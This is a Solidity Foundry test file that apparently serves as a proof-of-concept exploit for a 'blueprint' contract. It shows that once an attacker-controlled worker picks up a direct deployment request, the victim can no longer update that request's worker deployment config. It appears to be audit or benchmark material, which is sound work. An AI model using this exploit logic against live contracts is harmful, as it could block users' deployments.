// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_293_L00_r1 is ExhibitHarness {
    address victim = address(0xBEEF);
    address attackerWorker = address(0xCAFE);
    address controlWorker = address(0xD00D);

    function exploit() internal override {
        _victim(victim);
        _attacker(attackerWorker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        _setupPayment();

        bytes32 proj1 = keccak256("proj1");
        bytes32 req1 = _createControlRequest(proj1);
        _pickup(controlWorker, proj1, req1);

        bytes memory data1 = abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector,
            address(mockToken), proj1, req1, "newconfig"
        );
        vm.startPrank(victim);
        bool okBefore = _probe("updateConfig", address(blueprint), data1);
        vm.stopPrank();
        assertTrue(okBefore, "control update failed");

        bytes32 proj2 = keccak256("proj2");
        bytes32 req2 = _createDirectRequest(proj2);
        _pickup(attackerWorker, proj2, req2);

        bytes memory data2 = abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector,
            address(mockToken), proj2, req2, "newconfig2"
        );
        vm.startPrank(victim);
        bool okAfter = _probe("updateConfig", address(blueprint), data2);
        vm.stopPrank();
        assertFalse(okAfter, "direct request update succeeded unexpectedly");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);
    }

    function _createControlRequest(bytes32 proj) private returns (bytes32) {
        vm.prank(victim);
        return blueprint.createAgentWithToken(proj, "proposal", address(0), "url", address(mockToken));
    }

    function _createDirectRequest(bytes32 proj) private returns (bytes32) {
        vm.prank(victim);
        return blueprint.createProjectIDAndDeploymentRequest(proj, "proposal2", "url2");
    }

    function _pickup(address worker, bytes32 proj, bytes32 req) private {
        vm.prank(worker);
        blueprint.submitDeploymentRequest(proj, req);
    }
}
